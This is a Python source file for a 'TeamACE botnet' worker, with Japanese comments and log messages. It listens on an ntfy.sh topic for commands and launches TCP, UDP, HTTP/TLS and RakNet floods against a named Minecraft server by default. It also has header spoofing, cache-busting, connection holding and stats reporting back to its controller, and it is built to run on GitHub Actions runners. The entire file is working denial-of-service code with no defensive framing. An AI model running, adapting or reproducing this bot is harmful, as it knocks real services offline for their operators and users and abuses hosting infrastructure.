# main.py — TeamACE botnet ワーカー
#   ping/tcp/udp/http + TLS(443) + path/bust + ka/pipe/rd/hold + snd + uburst/urand/rak
#   + STOP即停止 + stats 429バックオフ + ハートビート180秒 + 起動時readyをずらして再試行
#   反映は Commit 後に Run workflow し直し。

import asyncio
import json
import os
import queue
import random
import socket
import ssl
import struct
import sys
import threading
import time
import urllib.error
import urllib.request

TOPIC = os.environ.get("TOPIC", "24san-fire-7qx2m9fk")
STATS_BASE = os.environ.get("STATS_TOPIC", "24san-stat-7qx2m9fk")
CONTROL = "https://ntfy.sh"
STATS_CONTROL = (os.environ.get("STATS_CONTROL") or CONTROL).rstrip("/")
DEFAULT_HOST = "24san.org"
DEFAULT_PORT = 25565
TIMEOUT = float(os.environ.get("TIMEOUT") or 4.0)
STATUS_PROTOCOL = int(os.environ.get("STATUS_PROTOCOL") or 770)
WORKERS = int(os.environ.get("WORKERS") or 512)
PIN = int(os.environ.get("PIN") or 0)
STATS_EVERY = float(os.environ.get("STATS_EVERY") or 30)
RUN_ID = os.environ.get("GITHUB_RUN_ID", "local")
WORKER_ENV = (os.environ.get("WORKER") or "").strip()
TAG = (os.environ.get("TAG") or "A").strip() or "A"
STATS_TOPIC = (STATS_BASE + "-" + TAG.lower() + WORKER_ENV.zfill(2)) if WORKER_ENV else STATS_BASE
CRLF = bytes((13, 10))
RAK_MAGIC = bytes.fromhex("00ffff00fefefefefdfdfdfd12345678")

UA_POOL = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.2 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64; rv:134.0) Gecko/20100101 Firefox/134.0",
]


def _fork_name():
    if WORKER_ENV:
        return TAG + "-" + WORKER_ENV.zfill(2)
    base = os.environ.get("REPL_SLUG") or os.environ.get("REPL_ID") or socket.gethostname()
    return base[:12] + "/" + str(os.getpid())


FORK = _fork_name()
commands = queue.Queue()
LAST_STATS = {"stats": None, "cfg": None, "hb": 0.0}
STOP_STATE = {"version": 0, "at": 0.0, "id": None}


def log(msg):
    print(time.strftime("[%H:%M:%S]"), "[" + FORK + "]", msg, flush=True)


def summary(line):
    p = os.environ.get("GITHUB_STEP_SUMMARY")
    if not p:
        return
    try:
        with open(p, "a", encoding="utf-8") as f:
            f.write(line + chr(10))
    except Exception:
        pass


def varint(n):
    out = bytearray()
    while True:
        b = n & 0x7F
        n >>= 7
        if n:
            out.append(b | 0x80)
        else:
            out.append(b)
            return bytes(out)


def mc_str(s):
    b = s.encode("utf-8")
    return varint(len(b)) + b


def build_ping(host, port):
    body = (
        b"\x00" + varint(STATUS_PROTOCOL) + mc_str(host or DEFAULT_HOST)
        + struct.pack(">H", int(port) & 0xFFFF) + varint(1)
    )
    return varint(len(body)) + body + b"\x01\x00"


def build_rak_ping():
    b = bytearray(33)
    b[0] = 0x01
    b[1:9] = (int(time.time() * 1000) & 0x7FFFFFFFFFFFFFFF).to_bytes(8, "big")
    b[9:25] = RAK_MAGIC
    b[25:33] = random.getrandbits(63).to_bytes(8, "big")
    return bytes(b)


def default_cfg():
    return {
        "mode": (os.environ.get("MODE") or "ping").strip().lower(),
        "host": (os.environ.get("HOST") or DEFAULT_HOST).strip() or DEFAULT_HOST,
        "ip": (os.environ.get("TARGET_IP") or "").strip(),
        "port": int(os.environ.get("PORT") or DEFAULT_PORT),
        "bytes": int(os.environ.get("BYTES") or 1400),
        "conns": int(os.environ.get("WORKERS") or WORKERS),
        "timeout": float(os.environ.get("TIMEOUT") or TIMEOUT),
        "pin": int(os.environ.get("PIN") or PIN),
        "repeat": 1,
        "gap": 0.0,
        "path": os.environ.get("HTTP_PATH", "/"),
        "bust": 1,
        "ka": int(os.environ.get("KA") or 1),
        "pipe": int(os.environ.get("PIPE") or 0),
        "rd": int(os.environ.get("RD") or 0),
        "hold": float(os.environ.get("HOLD") or 0.0),
        "snd": int(os.environ.get("SND") or 1),
        "uburst": int(os.environ.get("UBURST") or 16),
        "urand": int(os.environ.get("URAND") or 0),
        "rak": int(os.environ.get("RAK") or 0),
    }


def merge_cfg(base, over):
    cfg = dict(base)
    if not over:
        return cfg
    if over.get("mode"):
        cfg["mode"] = str(over["mode"]).strip().lower()
    if over.get("host"):
        cfg["host"] = str(over["host"]).strip()
    if "ip" in over:
        cfg["ip"] = str(over.get("ip") or "").strip()
    for k in ("port", "bytes", "conns", "pin", "repeat", "bust", "ka", "pipe", "rd", "snd", "uburst", "urand", "rak"):
        v = over.get(k)
        if v not in (None, ""):
            try:
                cfg[k] = int(float(v))
            except Exception:
                pass
    for k in ("timeout", "gap", "hold"):
        v = over.get(k)
        if v not in (None, ""):
            try:
                cfg[k] = float(v)
            except Exception:
                pass
    if over.get("path"):
        cfg["path"] = str(over["path"]).strip() or "/"
    return cfg


def resolve_ip(host, ip):
    if ip:
        return ip
    try:
        return socket.getaddrinfo(host, None, socket.AF_INET, socket.SOCK_STREAM)[0][4][0]
    except Exception:
        return host


def new_stats():
    return {"sent": 0, "ok": 0, "err": 0, "connected": 0, "bytes": 0, "pin": 0, "replies": 0, "kinds": {}}


def bump(stats, key):
    stats["kinds"][key] = stats["kinds"].get(key, 0) + 1


def kinds_str(stats, n=4):
    return " ".join("%s=%d" % kv for kv in sorted(stats["kinds"].items(), key=lambda kv: -kv[1])[:n])


def publish_stats(phase, elapsed, stats, cfg=None, final=False, retries=4):
    msg = {
        "run": RUN_ID, "worker": FORK, "phase": phase,
        "elapsed": round(float(elapsed), 1),
        "sent": stats["sent"], "connected": stats.get("connected", 0),
        "ok": stats["ok"], "err": stats["err"], "bytes": stats.get("bytes", 0),
        "pin": stats.get("pin", 0), "replies": stats.get("replies", 0),
        "kinds": stats.get("kinds", {}), "final": bool(final), "ts": int(time.time()),
    }
    if cfg:
        msg["mode"] = cfg.get("mode")
        msg["host"] = cfg.get("host")
        msg["ip"] = cfg.get("ip")
        msg["port"] = cfg.get("port")
        msg["req_bytes"] = cfg.get("bytes")
        msg["path"] = cfg.get("path")
        msg["conns"] = cfg.get("conns")
        msg["timeout"] = cfg.get("timeout")
        msg["repeat"] = cfg.get("repeat")
        msg["ka"] = cfg.get("ka")
        msg["rd"] = cfg.get("rd")
        msg["hold"] = cfg.get("hold")
        msg["snd"] = cfg.get("snd")
        msg["uburst"] = cfg.get("uburst")
        msg["rak"] = cfg.get("rak")
    data = json.dumps(msg, separators=(",", ":"), ensure_ascii=False).encode("utf-8")
    backoff = (2.5, 6.0, 12.0, 25.0)
    for attempt in range(retries + 1):
        try:
            req = urllib.request.Request(
                "%s/%s" % (STATS_CONTROL, STATS_TOPIC), data=data,
                headers={"User-Agent": "24san-worker-stats", "Content-Type": "text/plain; charset=utf-8"},
                method="POST",
            )
            with urllib.request.urlopen(req, timeout=5) as r:
                r.read()
            if attempt:
                log("stats publish 復帰 (%s) retry=%d" % (phase, attempt))
            return True
        except urllib.error.HTTPError as e:
            if e.code == 429 and attempt < retries:
                w = backoff[min(attempt, len(backoff) - 1)] + random.random() * 2.0
                time.sleep(w)
                continue
            log("stats publish失敗 (%s): %s" % (phase, e))
            return False
        except Exception as e:
            log("stats publish失敗 (%s): %s" % (phase, e))
            return False


def make_payload(n):
    n = max(0, int(n))
    if n <= 0:
        return b""
    chunk = os.urandom(min(n, 2048))
    return (chunk * (n // len(chunk) + 1))[:n]


def http_head(host, method, path, payload, keep):
    ua = random.choice(UA_POOL)
    h = ("%s %s HTTP/1.1" % (method, path)).encode()
    h += CRLF + ("Host: %s" % host).encode() + CRLF
    h += b"User-Agent: " + ua.encode() + CRLF
    h += b"Accept: text/html,application/xhtml+xml,application/json;q=0.9,*/*;q=0.8" + CRLF
    h += b"Accept-Language: ja,en-US;q=0.8,en;q=0.6" + CRLF
    h += b"Accept-Encoding: gzip, deflate, br" + CRLF
    h += b"Cache-Control: no-cache" + CRLF
    h += b"Pragma: no-cache" + CRLF
    if random.random() < 0.6:
        fake = "%d.%d.%d.%d" % (random.randint(1, 223), random.randint(0, 255), random.randint(0, 255), random.randint(1, 254))
        h += ("X-Forwarded-For: %s" % fake).encode() + CRLF
        h += ("X-Real-IP: %s" % fake).encode() + CRLF
    h += b"Connection: " + (b"keep-alive" if keep else b"close") + CRLF
    if payload:
        h += b"Content-Type: application/x-www-form-urlencoded" + CRLF
        h += ("Content-Length: %d" % len(payload)).encode() + CRLF
    h += CRLF
    return h + (payload or b"")


async def http_read_resp(reader, tmo, rd, stats):
    line = await asyncio.wait_for(reader.readline(), tmo)
    if not line:
        stats["err"] += 1
        bump(stats, "http:empty")
        return False
    parts = line.split()
    code = parts[1].decode("ascii", "replace") if len(parts) > 1 else "?"
    bump(stats, "http:" + code)
    stats["ok"] += 1
    while True:
        hl = await asyncio.wait_for(reader.readline(), tmo)
        if not hl or not hl.strip():
            break
    if rd > 0:
        try:
            got = await asyncio.wait_for(reader.read(rd), tmo)
            stats["bytes"] += len(got)
        except Exception:
            pass
    return True


async def ping_once(ip, port, packet, stats, tmo):
    stats["sent"] += 1
    try:
        reader, writer = await asyncio.wait_for(asyncio.open_connection(ip, port), tmo)
    except Exception as e:
        stats["err"] += 1
        bump(stats, "connect:" + type(e).__name__)
        return
    stats["connected"] += 1
    try:
        writer.write(packet)
        await writer.drain()
        stats["bytes"] += len(packet)
        data = b""
        while len(data) < 64:
            chunk = await asyncio.wait_for(reader.read(64 - len(data)), tmo)
            if not chunk:
                break
            data += chunk
        if len(data) >= 64:
            stats["ok"] += 1
        else:
            stats["err"] += 1
            bump(stats, "read:empty" if not data else "read:%dB" % len(data))
    except Exception as e:
        stats["err"] += 1
        bump(stats, "read:" + type(e).__name__)
    finally:
        try:
            writer.transport.abort()
        except Exception:
            pass


async def tcp_conn(ip, port, cfg, blobs, stats, tmo):
    payload = blobs["payload"]
    snd = max(1, int(cfg.get("snd") or 1))
    hold = max(0.0, float(cfg.get("hold") or 0))
    stats["sent"] += 1
    try:
        reader, writer = await asyncio.wait_for(asyncio.open_connection(ip, port), tmo)
    except Exception as e:
        stats["err"] += 1
        bump(stats, "connect:" + type(e).__name__)
        return
    stats["connected"] += 1
    try:
        for i in range(snd):
            writer.write(payload)
            await writer.drain()
            stats["bytes"] += len(payload)
            if i > 0:
                stats["sent"] += 1
        if hold > 0:
            t_end = time.time() + hold
            while time.time() < t_end:
                left = max(0.05, min(1.0, t_end - time.time()))
                try:
                    chunk = await asyncio.wait_for(reader.read(8192), left)
                except asyncio.TimeoutError:
                    continue
                if not chunk:
                    break
                stats["bytes"] += len(chunk)
        else:
            try:
                await asyncio.wait_for(reader.read(64), min(tmo, 1.0))
            except Exception:
                pass
        stats["ok"] += 1
    except Exception as e:
        stats["err"] += 1
        bump(stats, "send:" + type(e).__name__)
    finally:
        try:
            writer.transport.abort()
        except Exception:
            pass


async def http_conn(ip, cfg, blobs, stats, tmo):
    host = cfg["host"]
    port = int(cfg["port"])
    ka = max(1, int(cfg.get("ka") or 1))
    rd = max(0, int(cfg.get("rd") or 0))
    hold = max(0.0, float(cfg.get("hold") or 0))
    pipe = bool(int(cfg.get("pipe") or 0))
    payload = blobs["payload"]
    method = "POST" if payload else "GET"
    stats["sent"] += 1
    try:
        if port == 443:
            ctx = ssl.create_default_context()
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
            reader, writer = await asyncio.wait_for(
                asyncio.open_connection(ip, port, ssl=ctx, server_hostname=host), tmo)
        else:
            reader, writer = await asyncio.wait_for(asyncio.open_connection(ip, port), tmo)
    except Exception as e:
        stats["err"] += 1
        bump(stats, "connect:" + type(e).__name__)
        return
    stats["connected"] += 1
    try:
        base = str(cfg.get("path") or "/")
        paths = []
        for i in range(ka):
            p = base
            if cfg.get("bust", 1):
                sep = "&" if "?" in p else "?"
                p = "%s%sb=%d" % (p, sep, (int(time.time() * 1000) + i * 7919 + random.randint(0, 9999)) % 1000000007)
            paths.append(p)
        if pipe and ka > 1:
            buf = b"".join(http_head(host, method, p, payload, i < ka - 1) for i, p in enumerate(paths))
            writer.write(buf)
            await writer.drain()
            stats["bytes"] += len(buf)
            stats["sent"] += ka - 1
            for i in range(ka):
                if not await http_read_resp(reader, tmo, 0, stats):
                    break
        else:
            for i, p in enumerate(paths):
                buf = http_head(host, method, p, payload, i < ka - 1)
                writer.write(buf)
                await writer.drain()
                stats["bytes"] += len(buf)
                if i > 0:
                    stats["sent"] += 1
                if not await http_read_resp(reader, tmo, rd, stats):
                    break
        if hold > 0:
            t_end = time.time() + hold
            while time.time() < t_end:
                left = max(0.05, min(1.0, t_end - time.time()))
                try:
                    chunk = await asyncio.wait_for(reader.read(8192), left)
                except asyncio.TimeoutError:
                    continue
                if not chunk:
                    break
                stats["bytes"] += len(chunk)
    except Exception as e:
        stats["err"] += 1
        bump(stats, "read:" + type(e).__name__)
    finally:
        try:
            writer.transport.abort()
        except Exception:
            pass


async def udp_once(ip, port, payload, stats):
    stats["sent"] += 1
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        sock.setblocking(False)
        try:
            sock.sendto(payload, (ip, port))
        finally:
            sock.close()
        stats["ok"] += 1
        stats["bytes"] += len(payload)
    except Exception as e:
        stats["err"] += 1
        bump(stats, type(e).__name__)


async def one_shot(ip, cfg, blobs, stats, tmo):
    m = cfg["mode"]
    if m == "tcp":
        await tcp_conn(ip, cfg["port"], cfg, blobs, stats, tmo)
    elif m == "http":
        await http_conn(ip, cfg, blobs, stats, tmo)
    elif m == "udp":
        await udp_once(ip, cfg["port"], blobs["payload"], stats)
    else:
        await ping_once(ip, cfg["port"], blobs["ping"], stats, tmo)


def make_blobs(cfg):
    n = max(0, int(cfg["bytes"]))
    payload = make_payload(n)
    if int(cfg.get("rak") or 0):
        rk = build_rak_ping()
        if n > len(rk):
            rk = rk + payload[:n - len(rk)]
        payload = rk
    return {
        "ping": build_ping(cfg["host"], cfg["port"]),
        "payload": payload,
        "path": str(cfg.get("path") or "/"),
        "method": "POST" if n > 0 else "GET",
    }


async def worker(deadline, ip, cfg, blobs, stats, tmo):
    while time.time() < deadline:
        await one_shot(ip, cfg, blobs, stats, tmo)


async def udp_worker(deadline, ip, port, payload, cfg, stats):
    burst = max(1, int(cfg.get("uburst") or 16))
    urand = int(cfg.get("urand") or 0)
    rak = int(cfg.get("rak") or 0)
    full = payload or b"x"
    minlen = len(full) if rak else 1
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        sock.setblocking(False)
        try:
            sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 1 << 20)
        except Exception:
            pass
    except Exception as e:
        stats["err"] += 1
        bump(stats, "socket:" + type(e).__name__)
        return
    try:
        while time.time() < deadline:
            for _ in range(burst):
                data = full
                if urand and len(full) > minlen:
                    data = full[:random.randint(minlen, len(full))]
                try:
                    sock.sendto(data, (ip, port))
                    stats["sent"] += 1
                    stats["ok"] += 1
                    stats["bytes"] += len(data)
                except BlockingIOError:
                    break
                except Exception as e:
                    stats["sent"] += 1
                    stats["err"] += 1
                    bump(stats, type(e).__name__)
            if rak:
                try:
                    while True:
                        d = sock.recv(2048)
                        if not d:
                            break
                        if d[0] == 0x1C:
                            stats["replies"] += 1
                            bump(stats, "pong")
                except BlockingIOError:
                    pass
                except Exception:
                    pass
            await asyncio.sleep(0)
    finally:
        try:
            sock.close()
        except Exception:
            pass


async def pin_worker(deadline, ip, cfg, blobs, stats, tmo):
    mode = cfg["mode"]
    port = int(cfg["port"])
    host = cfg["host"]
    while time.time() < deadline:
        try:
            if mode == "http" and port == 443:
                ctx = ssl.create_default_context()
                ctx.check_hostname = False
                ctx.verify_mode = ssl.CERT_NONE
                reader, writer = await asyncio.wait_for(
                    asyncio.open_connection(ip, port, ssl=ctx, server_hostname=host), tmo)
            else:
                reader, writer = await asyncio.wait_for(asyncio.open_connection(ip, port), tmo)
        except Exception as e:
            bump(stats, "pin_c:" + type(e).__name__)
            await asyncio.sleep(0.25)
            continue
        stats["connected"] += 1
        stats["sent"] += 1
        try:
            if mode == "http":
                p = str(cfg.get("path") or "/")
                sep = "&" if "?" in p else "?"
                p = "%s%sb=%d" % (p, sep, (int(time.time() * 1000) + random.randint(0, 99999)) % 1000000007)
                req = http_head(host, "GET", p, b"", True)
                writer.write(req)
                stats["bytes"] += len(req)
            else:
                first = blobs["ping"] if mode == "ping" else blobs["payload"]
                writer.write(first)
                stats["bytes"] += len(first)
            await writer.drain()
            while time.time() < deadline:
                try:
                    chunk = await asyncio.wait_for(reader.read(16384), 3.0)
                except asyncio.TimeoutError:
                    continue
                if not chunk:
                    break
                stats["bytes"] += len(chunk)
                await asyncio.sleep(0.05)
            stats["ok"] += 1
        except Exception as e:
            bump(stats, "pin_r:" + type(e).__name__)
        finally:
            try:
                writer.transport.abort()
            except Exception:
                pass


async def strike(start, duration, cfg=None):
    cfg = merge_cfg(default_cfg(), cfg)
    conns = max(1, int(cfg["conns"]))
    tmo = max(0.3, float(cfg["timeout"]))
    rounds = max(1, int(cfg["repeat"]))
    gap = max(0.0, float(cfg["gap"]))
    pin = max(0, int(cfg["pin"]))
    total = max(2.0, float(duration))
    per = total / rounds

    stats = new_stats()
    stats["pin"] = pin
    stop_v0 = STOP_STATE["version"]

    delay = start - time.time()
    if delay > 0:
        log("合図: 開始まで %.1f 秒待機 (mode=%s %s:%d conns=%d tmo=%.1fs pin=%d ka=%d snd=%d ub=%d rak=%d %ds×%d)" % (
            delay, cfg["mode"], cfg["host"], cfg["port"], conns, tmo, pin,
            int(cfg.get("ka") or 1), int(cfg.get("snd") or 1), int(cfg.get("uburst") or 16),
            int(cfg.get("rak") or 0), total, rounds))
        while time.time() < start and STOP_STATE["version"] == stop_v0:
            await asyncio.sleep(min(0.25, max(0.05, start - time.time())))
        if STOP_STATE["version"] != stop_v0:
            log("■ STOP: 開始待ちの間に停止合図 → 発射しません")
            await asyncio.to_thread(publish_stats, "final", 0.0, stats, cfg, True)
            await asyncio.to_thread(publish_stats, "ready", 0.0, stats, cfg, False, 1)
            return
    else:
        log("合図: %.1f 秒遅れ → 即開始" % (-delay))
        start = time.time()

    ip = resolve_ip(cfg["host"], cfg["ip"])
    blobs = make_blobs(cfg)

    probe = new_stats()
    for _ in range(3):
        try:
            await one_shot(ip, cfg, blobs, probe, tmo)
        except Exception:
            pass
        await asyncio.sleep(min(0.3, tmo))
    log("事前probe(3回): %s %s(%s):%d path=%s ok=%d err=%d %s" % (
        cfg["mode"], cfg["host"], ip, cfg["port"], cfg.get("path") or "-",
        probe["ok"], probe["err"], kinds_str(probe)))

    log("=== 開始: %s %s:%s / conns=%d / tmo=%.1fs / pin=%d / ka=%d pipe=%d rd=%d snd=%d hold=%.0fs uburst=%d rak=%d / %ds = %dラウンド×%.0fs ===" % (
        cfg["mode"].upper(), cfg["host"], cfg["port"], conns, tmo, pin,
        int(cfg.get("ka") or 1), int(cfg.get("pipe") or 0), int(cfg.get("rd") or 0),
        int(cfg.get("snd") or 1), float(cfg.get("hold") or 0), int(cfg.get("uburst") or 16),
        int(cfg.get("rak") or 0), total, rounds, per))
    t0 = time.time()
    end_all = t0 + total
    await asyncio.to_thread(publish_stats, "strike", 0.0, stats, cfg)
    last_pub = t0
    last_at, last_sent = t0, 0
    stopped_early = False

    for r in range(rounds):
        if time.time() >= end_all or STOP_STATE["version"] != stop_v0:
            stopped_early = STOP_STATE["version"] != stop_v0
            break
        r_deadline = min(end_all, time.time() + per)
        if cfg["mode"] == "udp":
            tasks = [asyncio.create_task(udp_worker(r_deadline, ip, cfg["port"], blobs["payload"], cfg, stats)) for _ in range(conns)]
        else:
            tasks = [asyncio.create_task(worker(r_deadline, ip, cfg, blobs, stats, tmo)) for _ in range(conns)]
            if pin > 0:
                tasks += [asyncio.create_task(pin_worker(r_deadline, ip, cfg, blobs, stats, tmo)) for _ in range(pin)]
        while time.time() < r_deadline:
            if STOP_STATE["version"] != stop_v0:
                stopped_early = True
                log("■ STOP: ラウンド %d/%d を中断 (%s)" % (r + 1, rounds, FORK))
                break
            await asyncio.sleep(min(0.25, max(0.05, r_deadline - time.time())))
            now = time.time()
            if now - last_at >= 5 or now >= r_deadline:
                dt = max(0.001, now - last_at)
                run = max(0.001, now - t0)
                ds = stats["sent"] - last_sent
                log("  %4.0fs(r%d/%d) 送信 %d (%5.0f/s, 平均 %5.0f/s) 接続 %d 成功 %d 失敗 %d %.1fMB pong=%d %s" % (
                    now - t0, r + 1, rounds, stats["sent"], ds / dt, stats["sent"] / run,
                    stats["connected"], stats["ok"], stats["err"],
                    stats["bytes"] / 1048576.0, stats.get("replies", 0), kinds_str(stats)))
                last_at, last_sent = now, stats["sent"]
            if now - last_pub >= STATS_EVERY:
                last_pub = now
                await asyncio.to_thread(publish_stats, "strike", now - t0, stats, cfg)
        if stopped_early:
            for t in tasks:
                t.cancel()
            try:
                await asyncio.gather(*tasks, return_exceptions=True)
            except BaseException:
                pass
            break
        await asyncio.gather(*tasks, return_exceptions=True)
        if r + 1 < rounds and gap > 0 and time.time() + gap < end_all:
            await asyncio.sleep(gap)

    el = max(0.001, time.time() - t0)
    if stopped_early:
        log("■ STOP で中断: 予定 %.0f 秒 → 実 %.0f 秒" % (total, el))
    log("=== 終了: %.0f 秒 / 送信 %d (%.0f/s) / 接続 %d / 成功 %d / 失敗 %d / %.1fMB / pong %d ===" % (
        el, stats["sent"], stats["sent"] / el, stats["connected"], stats["ok"], stats["err"],
        stats["bytes"] / 1048576.0, stats.get("replies", 0)))
    if stats["kinds"]:
        log("エラー内訳: " + kinds_str(stats, 8))
    summary("- [%s] mode=%s %s:%d conns=%d tmo=%.1f %d×%.0fs 送信 %d / 接続 %d / 成功 %d / 失敗 %d / pong %d%s" % (
        FORK, cfg["mode"], cfg["host"], cfg["port"], conns, tmo, rounds, per,
        stats["sent"], stats["connected"], stats["ok"], stats["err"], stats.get("replies", 0),
        " (STOP中断)" if stopped_early else ""))
    LAST_STATS["stats"] = stats
    LAST_STATS["cfg"] = cfg
    await asyncio.to_thread(publish_stats, "final", el, stats, cfg, True)
    await asyncio.to_thread(publish_stats, "ready", el, stats, cfg, False, 1)


def watch_control():
    since = int(time.time()) - 3
    while True:
        try:
            url = "%s/%s/json?since=%d" % (CONTROL, TOPIC, since)
            req = urllib.request.Request(url, headers={"User-Agent": "24san-fork"})
            with urllib.request.urlopen(req, timeout=300) as resp:
                for raw in resp:
                    line = raw.decode("utf-8", "replace").strip()
                    if not line.startswith("{"):
                        continue
                    try:
                        m = json.loads(line)
                    except Exception:
                        continue
                    if m.get("event") != "message":
                        continue
                    since = max(since, int(m.get("time", since)))
                    try:
                        _c = json.loads(m.get("message", ""))
                    except Exception:
                        _c = None
                    if isinstance(_c, dict) and (_c.get("stop") or str(_c.get("cmd", "")).lower() == "stop"):
                        STOP_STATE["version"] += 1
                        STOP_STATE["at"] = time.time()
                        STOP_STATE["id"] = m.get("id")
                        log("■ STOP 合図を受信 (#%d) → 攻撃を即中断します" % STOP_STATE["version"])
                    commands.put(m)
        except Exception as e:
            log("制御ストリームが切れました: %s → 2 秒後に再接続" % e)
            time.sleep(2)


async def listen_loop(end_ts, seen):
    last_hb = time.time()
    while time.time() < end_ts:
        wait_s = min(5.0, max(0.2, end_ts - time.time()))
        m = None
        try:
            m = await asyncio.to_thread(commands.get, True, wait_s)
        except queue.Empty:
            m = None
        if m is not None:
            mid = m.get("id")
            if mid not in seen:
                seen.add(mid)
                cmd = None
                start_t = 0.0
                dur_t = 0.0
                try:
                    parsed = json.loads(m.get("message", ""))
                    if isinstance(parsed, dict) and (parsed.get("stop") or str(parsed.get("cmd", "")).lower() == "stop"):
                        cmd = None
                    elif isinstance(parsed, dict) and "start" in parsed:
                        cmd = parsed
                        start_t = float(parsed["start"])
                        dur_t = float(parsed.get("duration", 60))
                except Exception:
                    cmd = None
                if cmd is not None:
                    if start_t + dur_t < time.time() - 2:
                        log("古い合図なのでスキップ")
                    else:
                        await strike(start_t, dur_t, cmd)
                        last_hb = time.time()
        if time.time() - last_hb >= 180:
            last_hb = time.time()
            st = LAST_STATS.get("stats") or new_stats()
            await asyncio.to_thread(publish_stats, "ready", 0.0, st, LAST_STATS.get("cfg"))


async def gha_main():
    start = float(os.environ.get("START") or 0)
    duration = float(os.environ.get("DURATION") or 0)
    listen_minutes = float(os.environ.get("LISTEN_MINUTES") or 330)
    listen_minutes = max(0.0, min(listen_minutes, 350.0))
    end_ts = time.time() + listen_minutes * 60
    cfg = default_cfg()
    log("起動: worker=%s / conns=%d / tmo=%.1fs / 待受 %.0f 分 / topic=%s / stats=%s (%s)" % (
        FORK, cfg["conns"], cfg["timeout"], listen_minutes, TOPIC, STATS_TOPIC, STATS_CONTROL))

    threading.Thread(target=watch_control, daemon=True).start()
    try:
        idx = int(WORKER_ENV or 1)
    except Exception:
        idx = 1
    await asyncio.sleep((idx % 20) * 0.4)
    for _try in range(3):
        if await asyncio.to_thread(publish_stats, "ready", 0.0, new_stats(), cfg, False, 2):
            break
        await asyncio.sleep(10)

    if duration >= 5:
        if start <= 0:
            start = time.time() + 5
        while time.time() < start:
            await asyncio.sleep(min(30.0, max(0.2, start - time.time())))
            if time.time() - LAST_STATS.get("hb", 0) > 180:
                LAST_STATS["hb"] = time.time()
                await asyncio.to_thread(publish_stats, "ready", 0.0, LAST_STATS.get("stats") or new_stats(), cfg)
        await strike(start, duration, cfg)
    else:
        log("最初の一斉攻撃はなし（待機のみ。go.py の y / f / a / b / c で発射）")

    if time.time() < end_ts:
        log("待機中: 親PCからの合図を待ちます（残り %.0f 分）" % ((end_ts - time.time()) / 60.0))
        await listen_loop(end_ts, set())
    await asyncio.to_thread(publish_stats, "bye", 0.0, new_stats(), cfg, True)
    log("待受時間が終了しました")


async def main():
    args = sys.argv[1:]
    if args and args[0] == "--gha":
        await gha_main()
        return
    if args and args[0] == "--now":
        dur = float(args[1]) if len(args) > 1 else 30.0
        await strike(time.time(), dur, default_cfg())
        return
    threading.Thread(target=watch_control, daemon=True).start()
    await asyncio.to_thread(publish_stats, "ready", 0.0, new_stats(), default_cfg())
    log("待機中: 親PCからの合図を待ちます (topic=%s / conns=%d)" % (TOPIC, default_cfg()["conns"]))
    await listen_loop(float("inf"), set())


if __name__ == "__main__":
    asyncio.run(main())
